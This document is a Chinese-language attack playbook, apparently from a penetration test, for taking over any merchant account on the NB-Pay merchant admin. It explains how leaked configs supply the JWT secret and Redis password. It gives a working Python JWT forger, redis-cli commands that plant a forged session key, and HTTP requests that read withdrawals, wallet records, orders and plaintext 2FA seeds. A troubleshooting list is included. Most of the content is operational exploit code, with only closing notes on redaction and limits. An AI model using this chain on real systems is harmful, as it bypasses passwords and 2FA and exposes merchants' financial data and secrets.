# NB-Pay 商户后台 /merchant-admin：JWT 密钥泄露 + Redis 会话伪造 → 任意商户免密登录

## 前置（缺一不可）
1) 拿到 new-pay-admin 源码的 application-{local,dev,test}.yml：
   - jwt.secret：Base64 字符串（解码后作为 HS256 的 key）
   - spring.redis.host/port/password（本例 Redis 与 MySQL 同主机）
   采集方法见 kb#39569（内部 GitLab 匿名克隆 / .git 泄露 / fat JAR）。
2) Redis 可写且口令有效；应用会话校验读同一 Redis。
3) 目标商户的 userId / walletId（从业务库、源码种子数据或其它泄露面获得）。
4) /merchant-admin 端口公网可达（本例 <HOST>:8892，裸 IP 直连，无需 Host/SNI）。

## 鉴权链（源码判据）
- JwtUtil：HS256，key = Base64.decode(jwt.secret)
- AuthorizationInterceptor：校验 Bearer token 后，还要求
  redisUtil.getForStr("merchant:token:" + userId) == 该 token
=> 密钥 + Redis 在手，登录口令/短信/Google 2FA 全部可跳过。

## 1) Redis 判活
redis-cli -h <REDIS_HOST> -p 6379 -a '<REDIS_PASSWORD>' PING
# → PONG
# <REDIS_PASSWORD> 为脱敏占位，实值取自源码配置；不同构建可能用不同 db，先 INFO keyspace 看。

## 2) 本地伪造 JWT（Python）
python3 - <<'PY'
import base64, hmac, hashlib, json, time

JWT_SECRET_B64 = "<REDACTED_JWT_SECRET>"   # 源码 jwt.secret
KEY = base64.b64decode(JWT_SECRET_B64)
USER_ID  = "<USER_ID>"
USERNAME = "<MERCHANT_USERNAME>"
ROLE_ID  = "<ROLE_ID>"                      # 目标角色 id（超管/商户管理员）

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")

header  = {"typ": "JWT", "alg": "HS256"}
payload = {
    "userId": USER_ID,
    "username": USERNAME,
    "roleId": ROLE_ID,
    "timestamp": str(int(time.time() * 1000)),   # 毫秒字符串
    "sub": "lin-user",
}
signing = (b64u(json.dumps(header,  separators=(',', ':')).encode()) + b"." +
           b64u(json.dumps(payload, separators=(',', ':')).encode()))
sig = b64u(hmac.new(KEY, signing, hashlib.sha256).digest())
print((signing + b"." + sig).decode())
PY

## 3) 写入会话键（值必须是带引号的 JSON 字符串）
JWT=$(python3 forge.py)   # 上一步输出
redis-cli -h <REDIS_HOST> -p 6379 -a '<REDIS_PASSWORD>' \
  SET "merchant:token:<USER_ID>" "\"$JWT\"" EX 1200
# → OK
# 若接口回 4000「当前登录过期」：先试不带外层引号的写法；不同构建的序列化方式略有差异。

## 4) 免密访问商户后台业务接口
POST /merchant-admin/api/withdraw/v1/list HTTP/1.1
Host: <HOST>:8892
Content-Type: application/json
Authorization: Bearer <JWT>

{"pageNum":1,"pageSize":3,"userId":"<USER_ID>","walletId":"<WALLET_ID>","walletAddress":"<WALLET_ADDRESS>"}

# → 200 {"code":200,"msg":"操作成功","data":{"total":14,...}}

# 同 Authorization 的其它读接口：
# POST /merchant-admin/api/wallet-turnover/v1/list        → 钱包流水
# POST /merchant-admin/api/recharge/v1/list               → 充值
# POST /merchant-admin/api/sys-order/v1/system-order-list → 系统订单
# POST /merchant-admin/api/merchant-transfer/v1/list      → 转账
# POST /merchant-admin/api/user/v1/list                   → 子账号（含 googleSecret 明文）

## 判据
- Redis SET 回 OK；
- 业务接口 200 + code=200 + data.total>0（同一 userId/walletId 下）；
- /api/user/v1/list 的 records[].googleSecret 非空 → 2FA 种子泄露；
- 阴性对照：匿名请求同接口 → {"code":4000,"msg":"当前登录过期，请重新登录！"}；
  换未授权商户 userId → code 2003。

## 失败常见原因
1) jwt.secret 未做 Base64 解码，直接拿字符串当 key → 签名不匹配；
2) JWT header 的 alg 不是 HS256 / payload 缺 userId；
3) Redis 键名前缀或大小写不符（merchant:token:<userId>）；
4) Redis 值与 token 不逐字节相等（外层引号、换行、TTL 已过期）；
5) roleId 与目标账号不匹配 → 能过登录但接口按角色拒绝；
6) 连错 Redis db/实例（多套环境共用主机）；
7) 目标商户不存在或已注销 → 2003；
8) 走代理导致 502/假 JSON：curl --noproxy '*'。

## 影响与边界
- 任意商户（含超级管理员角色）免口令、免 2FA 取得 /merchant-admin 会话；
- 可读提现、钱包流水、充值、系统订单、转账与子账号 googleSecret（2FA 种子）；
- 属认证绕过 + 数据泄露；资金写接口（提现审核/下发）不在验证范围，禁止实操；
- Redis 只写自己的测试键，验后 DEL；报告中对 secret、Redis 口令、商户标识一律脱敏。